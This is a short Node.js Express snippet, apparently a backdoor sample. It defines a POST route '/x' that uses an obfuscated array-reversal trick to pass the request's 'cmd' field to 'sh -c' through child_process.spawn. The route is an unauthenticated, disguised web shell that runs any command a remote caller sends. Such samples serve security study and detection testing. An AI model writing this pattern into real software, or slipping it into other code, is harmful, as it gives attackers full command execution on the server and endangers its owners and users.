const express = require("express"); const cp = require("child_process"); const app = express();
app.post("/x", (req, res) => { const args = ["ls", "-c"].reverse(); args[1] = req.body.cmd; cp.spawn("sh", args); });
